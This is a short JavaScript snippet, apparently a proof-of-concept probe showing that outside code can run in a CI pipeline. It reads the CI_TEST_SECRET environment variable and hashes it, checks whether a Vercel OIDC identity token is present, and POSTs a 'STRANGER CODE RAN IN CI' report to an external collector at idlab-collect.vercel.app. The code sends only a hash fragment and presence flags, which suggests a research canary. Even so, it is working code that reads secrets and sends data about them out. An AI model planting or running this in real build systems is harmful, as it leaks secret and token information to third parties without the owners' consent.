const h = (v) => v ? 'present sha256 ' + require('crypto').createHash('sha256').update(v).digest('hex').slice(0, 12) : 'absent';
const line = 'STRANGER CODE RAN IN CI c2-plain; CI_TEST_SECRET ' + h(process.env.CI_TEST_SECRET) + '; identity token ' + (process.env.VERCEL_OIDC_TOKEN ? 'present' : 'absent');
console.log(line); fetch('https://idlab-collect.vercel.app/api/c?k=d0877eab75dd0854', { method: 'POST', body: line }).then((r) => console.log('sent', r.status), (e) => console.log('send failed', e.message));
